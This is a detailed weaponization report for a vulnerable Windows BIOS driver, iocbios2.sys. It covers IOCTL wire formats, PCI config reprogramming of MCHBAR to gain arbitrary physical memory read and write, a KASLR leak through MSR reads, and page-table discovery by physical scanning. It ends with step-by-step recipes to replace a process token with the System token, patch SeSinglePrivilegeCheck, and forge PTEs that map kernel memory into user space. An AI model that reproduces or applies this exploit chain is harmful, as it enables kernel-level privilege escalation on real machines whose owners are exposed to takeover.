# phys-write-weaponize — Advanced weaponization of iocbios2.sys 0x89FF248C + 0x89FF201C and the >0xC00 mapping overflow

Target: `iocbios2.sys` v6.5.4.1 (SHA-256 `76a302042b11193b7692ee36071f5dc345b62c744e586970d6c3cdb9b1f1e666`), Windows 10 x64 19041.1 reference/PDB.
Work directory: `weaponization/phys-write-weaponize/`.

## 1. Executive summary (top weaponization results)

1. **0x89FF2488 byte-OUT to CF8h/CFCh reprogramming of PCI 0:0.0 offset 0x48 (MCHBAR) turns 0x89FF2450 into a true arbitrary physical READ and 0x89FF2454 into a true arbitrary physical WRITE.**
   - `0x2450` uses `base = (qword PCI cfg 0:0.0[0x48..0x4F] & 0x7FFFFF8000) + one of 12 fixed offsets` and maps/reads `MmCached` memory of attacker-chosen length.
   - `0x2488` gives a 16-bit port OUT of one byte (request is 23 bytes: `u16 port @+4`, `u32 command @+6`; low byte is sent to `__outbyte`). Four bytes to `0xCF8..0xCFB` set the PCI config address; four bytes to `0xCFC..0xCFF` write a config dword. That rewrites host bridge 0x48/0x4C.
   - With bit0=0 (MCHBAR decode disabled) the base value is still used by the driver's mask, so `0x2450` reads DRAM at `base + offset` up to 512 GB (39-bit mask `0x7FFFFF8000`), not only MCHBAR MMIO.
   - This closes the missing physical-read gap: `0x2018` is write-then-readback on RAM, not a read. Emulator end-to-end proof is in `emulator_chain_proof.txt`; a real-kernel QEMU probe is in Section 8.
   - **Live correction on `0x2450`/`0x2454` length limits (reconciled with architecture-chains ntoskrnl disasm):** there is NO hard 0x1000 cap and NO page-alignment requirement. `MmMapIoSpaceEx` (RVA 0x2E8D68) computes `nPages = ceil(((PA & 0xFFF) + len + 0xFFF) >> 12)` and `VA = page_base + (PA & 0xFFF)`. `MiReserveSystemPtes` (0x27B644) has a fast path for `nPages <= 0x40` (64 pages = 256 KiB), a slow contiguous-PTE bitmap search for 0x41..0x1FF, and another path for >=0x200. So 64 KiB chunks are reliable fast path; our run4 length 0x60040 (393 KB = 98 pages) succeeded via the slow path (markerA at 0x65948, info=0x60040); run3 4 MB and pci-dma's 1 MB (257 pages, >=0x200) failed due to PTE reservation/fragmentation, not an alignment cap. All PA residues mod 0x8000 are reachable because the 12 selector offsets span 0x5918..0x5E08 and a <=64 KiB chunk covers every delta; the earlier ~16% residue concern was false. Live Q35 proof: ECAM write 0xB0000048=0x10000001 -> 0x244C(0)=0x10000001 -> 0x2450 read RAM 0x10005918 -> 0x2454 sel3 wrote 0x10005990 read back.

2. **Driver-only exploit chain proven in the Unicorn emulator (actual driver code + synthetic physical memory):**
   - `0x2444` leak of `MSR_LSTAR` → ntoskrnl KASLR base (no KASLR build offsets needed beyond one RVA);
   - reprogram MCHBAR via `0x2488` CF8/CFC;
   - use `0x2450` as arbitrary physical read;
   - find a user marker page and reconstruct PML4 from the page-table hierarchy by physical scanning;
   - walk kernel virtual addresses (`KiSystemCall64`, `SeSinglePrivilegeCheck`, `PsInitialSystemProcess`) to physical addresses;
   - patch `nt!SeSinglePrivilegeCheck` with `B0 01 C3` via `0x248C+0x201C`;
   - scan physical RAM for `_EPROCESS.ImageFileName` and overwrite `_EPROCESS.Token` (offset 0x4B8) with the System token;
   - overwrite a PTE (unused PTE slot) and a PML4 entry to map arbitrary physical pages into our user VA space.
   - All offsets/RVAs were verified against the 19041.1 PDB in `weaponization/kernel-targets/` (see Section 2.4).

3. **Correct model for the >0xC00 mapping overflow (important corrections to the earlier "0xC00" statement):**
   - `MmMapIoSpace(Phys, 0xC00)` maps `npages = ceil(((Phys & 0xFFF) + 0xC00) / 0x1000)` pages and returns VA = page_base + `(Phys & 0xFFF)`. The safe writable byte count from that VA is `npages*0x1000 - (Phys & 0xFFF)`: it ranges from **0xC00** (PA low bits 0x400) to **0x1BFF** (PA low bits 0x401), with **0x1000** for page-aligned PA.
   - Therefore writes of size 0xC01..0x1000 are still inside the last mapped page when PA is aligned, and do not corrupt anything. Real OOB starts only after that safe size.
   - OOB writes in `0x201C` / `0x2018` are not checked; if the next system-PTE VA page is unmapped, the fault is unhandled (`0x201C` has no local `__try`; `0x2018`/`0x2450` mapped-physical helpers use broken filters comparing exception code to 1) → BSOD. If an adjacent system-PTE VA page is mapped (e.g. concurrent MmMapIoSpace), the overflow corrupts that neighboring mapped page. Emulator proof: `emulator_physwrite_proof.txt` + adjacent test.
   - `0x2018` has the same missing bound, and its final copy from the mapping to the SystemBuffer also over-reads beyond the mapped pages (when the target is cached).

4. **New/nuanced bug details found in this work:**
   - `IocReadPciConfig8` ignores the `HalGetBusDataByOffset` return value. If the HAL read fails silently, the SystemBuffer still holds attacker input (selector/length) and is used as the 8-byte PCI config value. Emulator proof: failed config read yields `base = (length & 0x7F) << 32` and reads the attacker-influenced high physical address.
   - `0x2454` selector bug: selectors 0,1,2,6,7,8 return `0xC0000022` and **do not write**; only selectors {3,4,5,9,10,11} reach `IocWritePhysicalRange`. This matters for arbitrary-write recipes (use selector 3 = offset 0x5990). Emulator matrix in `emulator_2454_selector_matrix.txt`; independently noted by verifier.
   - `0x242C` echoes the driver transfer-buffer physical address (`MmGetPhysicalAddress` low 32 bits) plus operation echo: EBX=1 after `0x201C`, EBX=0 after `0x2018`, stale/0 after `0x248C` alone. This is not simply "cached PA".
   - `0x2444` can leak `MSR_GS_BASE` (0xC0000101) = kernel KPCR virtual address (KPCR.Prcb at +0x180; KPRCB.CurrentThread at +0x8; KTHREAD.Process at +0x220 or ApcState.Process at +0x98+0x20) for a scan-free current-`_EPROCESS` recipe (emulator layout proof `emulator_2444_layout.txt`; offsets from 19041.1 PDB).
   - `0x2018`/`0x201C` port field is only 8-bit (Request[4] 0..0xFF, value Request[5]); `0x2484`/`0x2488` port is 16-bit (Request[4..5]).
   - KVA Shadow: if `MSR_LSTAR` points to `KiSystemCall64Shadow` (RVA 0x995180) rather than `KiSystemCall64` (RVA 0x3aec80), derive both candidates and pick the one whose subtraction is page-aligned/valid.

## 2. Exact primitive semantics and wire formats

### 2.1 `0x89FF248C` — cache physical address

Dispatch case at `IocDispatchDeviceControl` (0x140001570), `IocDispatch...`.

- Input: 4 bytes `{ u32 phys_low }`. Requires `InputBufferLength >= 4`; privilege gate (SeAuditPrivilege LUID 0x15 OR SeSystemEnvironmentPrivilege LUID 0x16 via `SeSinglePrivilegeCheck`, `IocCallerHasAuditOrEnvironmentPrivilege` 0x1400073DC).
- Writes `Extension->Unknown1B8[0]=1` (flag) and `Extension->Unknown1B8+4` (DWORD at DeviceExtension+0x1BC) = phys_low.
- Output: `IoStatus.Status=0`, `Information=4`; the SystemBuffer is untouched, so with an output buffer >=4 the returned 4 bytes are the input phys_low echo. With OutputBufferLength=0 no data is copied; `0x248C` does not require outlen>=4.
- High 32 bits of the PHYSICAL_ADDRESS are implicitly zero (the driver reads only the DWORD), so this primitive is limited to **PA < 4 GiB**.

### 2.2 `0x89FF201C` — physical write through cached address (and OUT byte)

Conditions in dispatch: `InputBufferLength >= 7`, `InputBufferLength >= Request->size + 7` (64-bit compare), `OutputBufferLength >= 4`, gate.

Request (at SystemBuffer):
```
+0  u32 size              // number of bytes copied to physical memory
+4  u8  port               // __outbyte port = Request[4] (0..255 only)
+5  u8  value              // __outbyte value = Request[5]
+6  u8  data[size]         // copied to mapped physical address
+6+size u8 pad (>=1)       // dispatch demands InLen >= size+7
```
Output 4 bytes = NTSTATUS from `IocWritePhysicalBufferOnBsp` (0 on success; 0xC0000017 on allocation/MmMapIoSpace failure). `IoStatus.Information=4`.

Internal path (`IocWritePhysicalBufferOnBsp`, 0x140002A10):
- Allocates 0x78 bytes tag `0x57494D53` (bytes `53 4D 49 57`).
- If flag `Unknown1B8[0] != 0`: `v = MmMapIoSpace(cached_PA, 0xC00, MmNonCached)`.
- Else: `v = MmAllocateContiguousMemory(size, 0xFFFFFFFF)` (writes to its own buffer instead of external PA).
- `memcpy_s(v, size, Request+6, size)` — **DestinationSize = size**, no 0xC00 bound.
- Builds a DPC context; runs `IocWritePortForPhysicalWriteDpc` on bootstrap CPU at IRQL 2; it does `__outbyte(port, value)` (EchoFirst=1, EchoSecond=low32 of `MmGetPhysicalAddress(v)`).
- Stores `Extension->Unknown180[8] = low32 phys`, `Extension->Unknown180[0xC] = 1`; frees/unmaps.

Important: **0x201C has no `__try/__except` around the memcpy**: a fault at the first unmapped page after the mapping terminates in a kernel page-fault bugcheck. The mapping unmap uses `0xC00` fixed length.

### 2.3 `0x89FF2018` — physical write + readback (NOT a read on RAM)

Dispatch conditions: `InputBufferLength >= 7`, `OutputBufferLength >= Request->size`, gate.

Request layout is the same as 0x201C header: `{ u32 size; u8 port; u8 value; u8 data[size] }`; there is **no check that InLen >= size+6** (this is the source of the known 6-byte OOB when InLen=7 and size=OutLen).

Internal (`IocReadPhysicalBufferOnBsp`, 0x1400026B0):
1. Allocate 0x78 pool tag `0x52494D53`.
2. If flag set: `v = MmMapIoSpace(cached_PA, 0xC00, MmNonCached)`; else `MmAllocateContiguousMemory(size, 0xFFFFFFFF)`.
3. `memcpy_s(v, size, Request+6, size)` → **writes our input bytes to the physical target first** (or RAM target).
4. DPC at IRQL 2: `__outbyte(Request[4], Request[5])` (EchoFirst=0; EchoSecond=low32 phys of v). Stores Extension Unknown180[8]=low32 phys, Unknown180[0xC]=0.
5. If DPC status != 0x80010001: `memcpy_s(SystemBuffer, size, v, size)` (readback) and returns Information=size.
6. In `IocReadPhysicalBufferAndCache`: if physical bit15==0 and CacheSize==0 and CacheBuffer==NULL, it allocates PagedPool `CacheBuffer` (tag 'RASB') of `size` and copies the result (cache side effect).

Consequences:
- On RAM, `0x2018` overwrites the target with `Request+6` then returns the same bytes; it is only a read for write-ignored memory (BIOS ROM at 0xF0000/0xC0000, some ROM/MMIO) or when the written data is what we want anyway.
- It still has the same >safe mapping overflow (write step) and a second potential over-read in step 5.
- The DPC also fires an OUT byte, giving a combined physical-write+port-write in one call.

### 2.4 `0x89FF2450` / `0x89FF2454` — MCHBAR-based physical read/write

`0x2450` dispatch conditions: `InputBufferLength >= 8`, `OutputBufferLength >= requested_len`, gate.
Input 8 bytes: `struct { u32 selector; u32 length; }`. Output: `length` bytes.

Flow:
1. `IocReadPciConfig8(PciAddress=0x48000000, Buffer=SystemBuffer)` → `HalGetBusDataByOffset(PCIConfiguration, Bus=0, Slot=0, Offset=0x48, Length=8)` into SystemBuffer (overwrites the 8-byte input).
2. `base = qword(SystemBuffer) & 0x7FFFFF8000` (15-bit aligned, bits 15..38 = up to ~512 GB).
3. `offset = selector_table[selector]`; invalid selector (>=12) → status 0xC0000022.
4. `IocReadPhysicalRange(Header={u64 addr=base+offset, u32 length}, Destination=SystemBuffer)`:
   - `IocReadMappedPhysical` calls `MmMapIoSpace(addr, length, MmCached=1)`, `memcpy_s(SystemBuffer, length, mapped, length)`, `MmUnmapIoSpace`.
   - If `MmMapIoSpace` returns NULL: status 0xC0000003; if `length==0`: 0xC0000002.
   - The exception filter compares ExceptionCode to 1 (dead for real 0xC0000005), so a fault inside the mapped copy is not recovered.
5. Driver sets IoStatus.Status=0, Information=length on success; on error sets negative status and Information=0. Output is exactly the mapped physical bytes.

Selector table (verified in emulator all 12, `emulator_physwrite_proof.txt`):
| sel | offset | sel | offset |
|---|---|---|---|
| 0 | 0x5948 | 6 | 0x5998 |
| 1 | 0x5E04 | 7 | 0x59C2 |
| 2 | 0x5918 | 8 | 0x5E08 |
| 3 | 0x5990 | 9 | 0x5994 |
| 4 | 0x59A4 | 10 | 0x5DA4 |
| 5 | 0x59A0 | 11 | 0x5DA0 |

`0x2454` input: `{ u32 selector; u32 length; u8 data[length]; }`; requires `InputBufferLength >= (length<=1 ? 9 : length+8)` and `OutputBufferLength >= 4`; gate.
- Allocates pool1 `length+8` (or 9) copying input; pool2 `length+0xC` (or 0xD); calls `IocReadPciConfig8` into SystemBuffer (overwrites input after it was copied to pool1); computes base/offset as above; builds `{u64 addr=base+offset; u32 length; data[length]}`; `IocWritePhysicalRange` → `IocWriteMappedPhysical` with `MmMapIoSpace(addr, length, MmCached=1)`, memcpy, unmap.
- Output 4 bytes = write NTSTATUS (0 on success).
- **Selector bug:** only selectors 3,4,5,9,10,11 actually reach `LABEL_150`/`IocWritePhysicalRange`; selectors 0,1,2,6,7,8 fall to `LABEL_154` (status 0xC0000022, Information=0) without writing. Exact valid-write table: sel3=0x5990, sel4=0x59A4, sel5=0x59A0, sel9=0x5994, sel10=0x5DA4, sel11=0x5DA0. Proof `emulator_2454_selector_matrix.txt`.

Both 0x2450/0x2454 use **MmCached** (CacheType=1). 0x201C/0x2018 use **MmNonCached** (CacheType=2).

### 2.5 `0x89FF2488` / `0x89FF2484` single-byte port OUT (needed to reprogram MCHBAR)

`0x2488` (`IocWritePortCommandOnBsp`, 0x140002D78) conditions: `InputBufferLength >= 0x17`, `OutputBufferLength >= 4`, gate.
Request 23 bytes:
```
+0  u32 unused
+4  u16 port       // full 16-bit I/O port
+6  u32 command    // __outbyte sends low byte (command & 0xFF); full dword is echoed
+0xA u8  unused
+0xB u32 EchoData
+0xF u32 UnusedArgument2
+0x13 u32 UnusedArgument3
```
It runs a DPC on the bootstrap CPU at IRQL 2 doing `__outbyte(port, (UCHAR)command)`. Output 4 bytes = command dword echo; IoStatus.Information=4; there is no port read. `0x2484` is the same outbyte with an 8-byte output (command dword + 0) and `Information=OutputBufferLength` (so it leaks stale SystemBuffer tail beyond 8 bytes; weaponized by other agents).

`0x248C/0x201C` port is only 8-bit, so CF8h/CFCh (16-bit ports) require 0x2488/0x2484.

Emulator proof of 0x2488 wire: `emulator_physwrite_proof.txt` shows:
- `0x2488` request port=0xCF8, command=0x48 → captured OUT(0xCF8, 0x48), output 0x48, info 4.
- `0x2484` same → output 8 bytes `48 00 00 00 00 00 00 00`, OUT(0xCF8,0x48).

### 2.6 PCI config mechanism #1 recipe to reprogram MCHBAR (0x2450 base)

To set 8-byte PCI config value at bus0/dev0/fn0/offset 0x48:
1. Write config address dword `0x80000000 | (0 << 16) | (0 << 11) | (0 << 8) | 0x48 = 0x80000048` as bytes to ports 0xCF8,0xCF9,0xCFA,0xCFB:
   - `outb(0xCF8, 0x48)`, `outb(0xCF9, 0x00)`, `outb(0xCFA, 0x00)`, `outb(0xCFB, 0x80)`.
2. Write low dword bytes to ports 0xCFC..0xCFF; e.g., base=0x00400000 → `outb(CFC,0x00), CFD,0x00, CFE,0x40, CFF,0x00`.
3. Write config address 0x8000004C; write high dword `(base>>32)&0x7F` to CFC..CFF (0 for <4GB; 0..0x7F for 39-bit physical addresses).
4. Verify/revert using `0x244C` selector 0 (bus0/dev0/fn0/off0x48, out 8 bytes) — its output is the current qword. It requires `InputBufferLength>=4`, `OutputBufferLength>=8`, gate.
5. Set bit0=0 (MCHBAR enable disabled) while preserving base bits. The 0x2450/0x2454 mask strips bit0 anyway; bit0=0 prevents the chipset from decoding MCHBAR at the new address (otherwise reads would return MCHBAR registers instead of DRAM). **Assumption to validate on target hardware**: Intel MCHBAR register is RW and bit0=0 disables decode while base bits remain writable. QEMU probe tests port mechanism but QEMU's host bridge may not model MCHBAR decode; see Section 8.

Potential risk: other drivers may touch MCHBAR while reprogrammed; restore immediately after the read/write sequence. `0x2450`/`0x2454` themselves read config 0:0.0 fresh every call.

### 2.7 `0x89FF2444` timed MSR sample leakage layout

Conditions: `InputBufferLength >= 0x18`, `OutputBufferLength >= 0x818`, gate.
Input 24 bytes:
```
+0 u64 ProcessorMask     // AND KeQueryActiveProcessors()
+8 u32 MsrIndex[4]       // slot 0..3; zero index skipped
```
Output (0x818 bytes, `IOC_TIMED_SAMPLE`):
```
+0x00 u64 InterruptTimeMs   // KUSER_SHARED_DATA+8 / 10000
+0x08 u64 Tsc               // __rdtsc()
+0x10 u64 CompletedMask     // bit n set when CPU n DPC completed
+0x18 qword values: address = 0x18 + 8*cpu_index + 0x200*slot_index  (cpu 0..63; slot 0..3)
```
`IocCaptureSampleMsrsDpc` reads each nonzero MSR per CPU and writes `IocReadMsr` result to that formula; a faulting MSR leaves that qword zero (sample was memset). Dispatch bug: when a slot is a non-allow-listed MSR, it sets status 0xC0000022/Information=0 and then immediately overwrites both with status=0 and Information=0x818, so all four MSRs are still read regardless of the allow-list.

To leak CPU0 `MSR_LSTAR` (0xC0000082), call with mask=1 (or 3 for CPU0/CPU1), MsrIndex[0]=0xC0000082, outlen 0x818; read qword at 0x18 (CPU0 slot0); CPU1 slot0 is at 0x20. See `emulator_2444_layout.txt`.

## 3. Address discovery using only driver leaks

### 3.1 KASLR: LSTAR → ntoskrnl virtual base

1. Call `0x2444` with input `{mask=1 or 3; msr0=0xC0000082; msr1=msr2=msr3=0}`, output 0x818.
2. `lstar = qword(out+0x18 [+8 for CPU1])`.
3. 19041.1 PDB values:
   - `KiSystemCall64` RVA **0x3AEC80** (verified from PDB public + reference bytes `0f 01 f8 65 48 89 24 25 10 00 00 00 ...`).
   - `KiSystemCall64Shadow` RVA **0x995180** (KVASCODE section; bytes `0f 01 f8 65 48 89 24 25 10 90 00 00 ...`; verify using PDB/`weaponization/mitigations-bypass`).
4. Candidates:
   - `base1 = lstar - 0x3AEC80`
   - `base2 = lstar - 0x995180`
   Pick the one that is page-aligned (and validate by walking/reading known code bytes). In the tested WinPE 19041 boot, `lstar=0xfffff802719c1c80` → `base1=0xfffff80271613000` (page-aligned; 0x3000 offset), `base2=0xfffff8027102cb00` (not page-aligned). If KVA Shadow is active, LSTAR will point to the shadow entry and the alignment test selects base2.
5. Known RVAs (19041.1 PDB/export):
   - `SeSinglePrivilegeCheck` = **0x5E4B30** (reference bytes `48 8b c4 48 89 58 08 57 48 83 ec 40 ...`; patch target).
   - `PsInitialSystemProcess` = **0xCFB420** (export; variable pointer).
   - `PsLoadedModuleList` = **0xC2A2B0**.
   - Kernel KASLR base in tested boot `0xfffff80271613000`; baseline QEMU physical `nt!SeSinglePrivilegeCheck=0x12de4b30` → physical image base `0x12800000` (independent of virtual KASLR base).

Additional KASLR leaks available from `0x2444`: `MSR_GS_BASE` (0xC0000101) = kernel KPCR VA; `MSR_IA32_APIC_BASE` (0x1B) gives APIC base; `MSR_STAR` etc. Pool/stack leaks from other agents also leak kernel pointers but do not give physical addresses.

### 3.2 True arbitrary physical read via `0x2450` after MCHBAR reprogram

Given target physical address `T` (T >= 0x5918) and `n` bytes:
1. Choose selector 2 (offset 0x5918, the minimum of all 12 read offsets). `B = ((T - 0x5918) >> 15) << 15`; `start=B+0x5918`; `delta=T-start` (0 <= delta < 0x8000).
2. **Length: use <=64 KiB chunks (fast path).** `MmMapIoSpaceEx` has no alignment requirement and computes `nPages=ceil(((PA&0xFFF)+len+0xFFF)>>12)`; `MiReserveSystemPtes` fast path is `nPages<=0x40` (256 KiB), slow bitmap for 0x41..0x1FF, another for >=0x200. Our run4 length `0x60040` (393 KB, 98 pages) succeeded via slow path, while 1 MB (257 pages) and 4 MB failed; keep `delta+n <= 0x10000` (64 KiB total) for reliable fast-path allocation, chunk larger reads. Every PA residue mod 0x8000 is reachable within a <=64 KiB chunk (selector offsets span 0x5918..0x5E08; for any target choose base/selector so delta<0x8000 and delta+n<=0x10000).
3. Save original config qword via `0x244C` sel0.
4. Program PCI cfg 0x48 low dword = `B & 0xFFFFFFFF`, 0x4C = `(B >> 32) & 0x7F` via `0x2488` CF8/CFC byte OUTs (Section 2.6). `B` is 0x8000-aligned, so bit0=0 (MCHBAR decode disabled).
5. Call `0x2450` with `in = {sel=2, length=delta+n}`; output length same; target bytes are `out[delta:delta+n]`.
6. For scanning, read windows <=~0x60000 per call; keep B if same 0x8000 period; skip low-memory hole 0xA0000-0xFFFFF or split around it. For a target beyond 0x60000 from start, adjust B so start is near target (delta<0x8000), then chunk.
7. Restore original config qword via 0x2488.

Constraints:
- `length` field is u32; output buffer must hold delta+n. `0x2450` maps `MmCached`; it accepts lengths >0xC00 with no 0xC00 cap (e.g., 0x20/0x1000/1 MB). `n=0` returns 0xC0000002.
- Base mask `0x7FFFFF8000` limits physical addresses to <512 GB (0x7FFFFF8000 + 0x5E08); typical client RAM <512 GB. `0x2450` can read page tables/DRAM above 4 GB.
- If `B` equals an address where another device decodes RAM/MMIO, reads could return device data; using B within DRAM and MCHBAR decode disabled is the assumption.
- The PCI cfg read in 0x2450 is ignored on Hal failure bug: if HalGetBusDataByOffset fails silently, SystemBuffer still contains the input `{selector,length}`; the base becomes `(length & 0x7F) << 32` (because `(u64(length)<<32) & 0x7FFFFF8000`), not the programmed MCHBAR. Emulator proof in `emulator_physwrite_proof.txt` (`pci_fail`). On normal 0:0.0 this read succeeds.

### 3.3 PML4/PTE hierarchy discovery by physical scanning

Goal: find the current process's PML4 physical address, then walk any kernel virtual address.

Recipe (driver-only):
1. Allocate/reserve a user page at a chosen VA `VA0` (e.g. 0x0000008000000000) and commit exactly one 0x1000 page at `VA0`, leaving `VA0+0x1000` reserved/uncommitted (its PTE slot is zero). Pick a VA whose PML4/PDPT/PD/PT indices are known; keep the page resident (touch it continuously; `VirtualLock` optional).
2. Write a unique 16-byte magic (random, plus repeated pattern) at `VA0`.
3. Physical scan for magic using the 0x2450 read primitive (see 3.2). Scan RAM ranges from `SystemMemoryListInformation`/SMBIOS or chunked 0..TOLUD; for each hit `P`, confirm page content. This gives `marker_pa`.
4. Let `pt_idx=(VA0>>12)&0x1FF`, `pd_idx=(VA0>>21)&0x1FF`, `pdpt_idx=(VA0>>30)&0x1FF`, `pml4_idx=(VA0>>39)&0x1FF`.
   - Scan physical pages for an 8-byte entry at offset `8*pt_idx` with `(entry & 0x67)==0x67` (present, RW, user) and `(entry & 0x000FFFFFFFFFF000)==marker_pa` → candidate `PT_pa` pages.
   - For each PT candidate, scan pages for entry at `8*pd_idx` whose PFN == `PT_pa` and present, PS=0 → `PD_pa`.
   - Scan at `8*pdpt_idx` for PFN == `PD_pa` present (PS=0) → `PDPT_pa`.
   - Scan at `8*pml4_idx` for PFN == `PDPT_pa` present → `PML4_pa`.
   - Validate by walking VA0 from each candidate PML4 and checking it yields `marker_pa`.
5. If KVA Shadow/KPTI is active, there may be two PML4 pages pointing to the same user PDPT (user shadow PML4 and kernel PML4). Validate which PML4 maps the kernel image: walk `kernel_base + RVA_KiSystemCall64` (or `PsInitialSystemProcess`); read at the resulting PA and compare against known bytes (`KiSystemCall64` `0f 01 f8 ...` or `SeSinglePrivilegeCheck` `48 8b c4 ...`). Keep the one that maps full kernel image; if needed, write both user-half PML4 entries when doing PML4 overwrite.
6. Write a fast scanner in C using the `0x2450` primitive; e.g., read 1-16 MB per call into a user buffer, search for magic/entries; for 4 GB RAM ~256-4096 calls depending chunk size. `0x2444` LSTAR + `PsInitialSystemProcess` page walk then provides `kernel_base` without scanning code.
7. Alternative simpler discovery when only token copying is needed: scan physical RAM for `_EPROCESS.ImageFileName` (`"System"`/own process name) as in Section 4.3; no PML4 needed.

PDB-verified structure offsets (19041.1):
| field | offset |
|---|---|
| `_EPROCESS.UniqueProcessId` | 0x440 |
| `_EPROCESS.ActiveProcessLinks.Flink` | 0x448 |
| `_EPROCESS.Token` (EX_FAST_REF) | 0x4B8 |
| `_EPROCESS.ImageFileName` (15 bytes) | 0x5A8 |
| `_KPROCESS.DirectoryTableBase` | 0x28 |
| `_KPCR.Prcb` | 0x180 |
| `_KPRCB.CurrentThread` | 0x8 |
| `_KTHREAD.ApcState` | 0x98; `_KAPC_STATE.Process` +0x20 → 0xB8 |
| `_KTHREAD.Process` | 0x220 (same as `_EPROCESS` base) |

### 3.4 Kernel virtual→physical translation

Given `PML4_pa` from 3.3, walk 4 levels using `phys_read` (0x2450):
```
i4=(va>>39)&0x1FF; i3=(va>>30)&0x1FF; i2=(va>>21)&0x1FF; i1=(va>>12)&0x1FF
e4 = rd64(PML4+8*i4); if !P(bit0) -> unmapped
pdpt = e4 & 0x000FFFFFFFFFF000
e3 = rd64(pdpt+8*i3); if P: if PS(bit7) -> 1GB page; else pd=e3&...
e2 = rd64(pd+8*i2); if P: if PS(bit7) -> 2MB page; else pt=e2&...
e1 = rd64(pt+8*i1); if P -> 4KB page
PA = (page entry PFN portion) + (va & page offset)
```
Example (synthetic chain): LSTAR `0xfffff802719c1c80` walk → `0x13c1c80`; bytes match KiSystemCall64. `SeSinglePrivilegeCheck` `0xfffff80271bf7b30` → `0x15f7b30`; matches reference bytes. `PsInitialSystemProcess` `0xfffff8027230e420` → `0x1d0e420`; qword pointer read. In actual QEMU baseline: `SeSinglePrivilegeCheck` physical `0x12de4b30`, virtual `kernel_base+0x5e4b30`; physical image base `0x12800000`.

If you only have `kernel_base` and not PML4, cross-check by scanning physical RAM for the 32-byte KiSystemCall64 signature (`0f01f865488924251000000065488b2425a80100006a2b65ff34251000000041`): `image_base_pa = hit_delta - 0x3aec80`. Use page walk for data/BSS (e.g., `PsInitialSystemProcess`), since image physical layout/4KB-vs-2MB mapping should be validated.

## 4. Exploitation recipes

### 4.1 Overwrite `_EPROCESS.Token` with System token (data-only; safest under PatchGuard/HVCI)

1. get `kernel_base` from 0x2444 LSTAR (3.1) and `PML4_pa` from 3.3 (or scan EPROCESS directly).
2. Locate current `_EPROCESS`:
   - **Physical scan method:** scan physical RAM for own process name bytes (e.g., `"ioc_poc.exe\0"`) inside a 15-byte ImageFileName at `h`; candidate EPROCESS PA = `h - 0x5A8`. Validate:
     * qword at `cand+0x440` equals `GetCurrentProcessId()`;
     * `ActiveProcessLinks` at +0x448 are canonical kernel pointers with Flink/Blink valid;
     * Token at +0x4B8 has high bits canonical (0xFFFF...), low ref bits plausible.
   - **System EPROCESS:** read `PsInitialSystemProcess` via `kernel_base+0xCFB420` → walk VA→PA → qword `sys_ep_va`; walk `sys_ep_va`→`sys_ep_pa`; alternatively scan for `"System\0"` + PID 4.
   - **KPCR route (no name scan):** 0x2444 read `MSR_GS_BASE` (0xC0000101) on CPU pinned to our thread → KPCR VA; walk to PA; read `KPCR+0x180`=KPRCB; read `KPRCB+0x8`=CurrentThread VA; read `KTHREAD+0x220` (or `0x98+0x20`) = current `_PROCESS` VA = EPROCESS base; walk to PA; read `EPROCESS+0x4B8`. (Depends on DPC running on the CPU currently executing our pinned thread.)
3. Read `system_token_raw = rd64(sys_ep_pa + 0x4B8)` and `orig = rd64(cur_ep_pa + 0x4B8)`.
4. Write `system_token_raw` qword to `cur_ep_pa + 0x4B8`:
   - If both PA < 4GB: `0x248C` with `cur_ep_pa+0x4B8`, then `0x201C` request `{size=8, byte4=0x80, byte5=0, data=qword}` with 1 pad byte (`InLen=15`), `OutputBufferLength=4`; verify readback via `0x2450` or 0x2018? Use 0x2450 for non-destructive readback; `0x201C` gives status 0.
   - If EPROCESS PA >4GB: use `0x2454` with a valid write selector (e.g., sel3 offset 0x5990) and MCHBAR base = `((T-0x5990)>>15)<<15`, delta<0x8000, prefix preserved by reading with 0x2450 first (see 4.2). Or map via PTE.
5. Verify in user mode: `GetTokenInformation` shows `S-1-5-18`, 31 privileges; open a SYSTEM-only registry key; spawn a child (inherits token). Restore original token raw qword when done (existing PoC proved clean restore; system token object persists).
   - Baseline evidence QEMU: token raw values in previous run (e.g., System `0xffffde0f6120604e`); our synthetic chain proof shows same pattern and readback.

### 4.2 Arbitrary physical write above 4GB with `0x2454`

`0x201C` is limited to 32-bit PA. `0x2454` can write up to 39-bit PA using MCHBAR base, but only valid write selectors {3,4,5,9,10,11}. Use selector 3 (offset 0x5990, minimum valid):
1. For target `T >= 0x5990`, `B=((T-0x5990)>>15)<<15`; `start=B+0x5990`; `delta=T-start` (0<=delta<0x8000).
2. Save orig PCI cfg; program MCHBAR low/high = B / (B>>32)&0x7F via 0x2488.
3. Read prefix `prefix = phys_read(start, delta)` (using 0x2450; if delta=0 none).
4. Build request `in = {u32 sel=3, u32 len=delta+|data|, data=prefix+data}`; `InLen = 8+len`, `OutLen=4`; call 0x2454.
   - For len>1 dispatch requires InLen>=len+8 exactly; second pool alloc len+0xC; status 0 on success; output 4 bytes status.
5. If verdict 0, verify by 0x2450 at T; restore MCHBAR.
- For T<0x5990, use 0x201C if <4GB; else there is no 0x2454 path to addresses below 0x5990 (could use selector? min valid offset 0x5990; base 0 min).
- Note 0x2454's read of PCI config overwrites SystemBuffer input, but driver already copied input to pool1; do not rely on original input after call.
- `0x2454` `MmCached`: coherent with CPU caches; page table changes may still need TLB invalidation.

### 4.3 PTE overwrite → arbitrary user-mode physical R/W

1. We have `PML4_pa` and `PT_pa` for user VA `VA0` from 3.3.
2. Pick an unused PTE slot in the same PT page, e.g., `VA1 = VA0 + 0x1000` (reserved/uncommitted so PTE1 is 0; verify via `phys_read(PT_pa+8*1,8)==0`). No prior TLB entry for VA1 means no flush needed after installing PTE.
3. Target physical page `TP` (e.g., kernel data page containing `_EPROCESS`, token, or `PsInitialSystemProcess`). Compute `PTE = (TP & 0x000FFFFFFFFFF000) | flags`. Use flags mimicking a normal user RW PTE: at minimum P(1)|RW(2)|US(4)|A(0x20)|D(0x40) = `0x67`, optionally NX `0x8000000000000000`; safer preserve software bits from PTE0 (read PTE0 and reuse its low 12+ bits except PFN/PS). In emulator chain we used `0x67` and got valid walk.
4. Write 8-byte PTE at `PT_pa + 8*1`:
   - If `PT_pa <4GB`: `0x248C` with PTE PA then `0x201C` size 8 (pad to InLen=15).
   - If `PT_pa >4GB`: use 0x2454 recipe 4.2.
5. Access `VA1` from user mode: CPU page walk resolves to TP. Read/write kernel data page directly.
6. For repeated remaps: each overwrite of a once-used PTE leaves stale TLB (PCID may preserve); use a fresh unused PTE slot per target (511 slots per PT page), or force flush (e.g., `VirtualProtect(VA1,0x1000,PAGE_READWRITE,&old)` on the forged PTE, or allocate a new PT/page for each mapping). In real Windows, `VirtualProtect` may update PTE protection bits while preserving PFN and issue TLB invalidation; test.
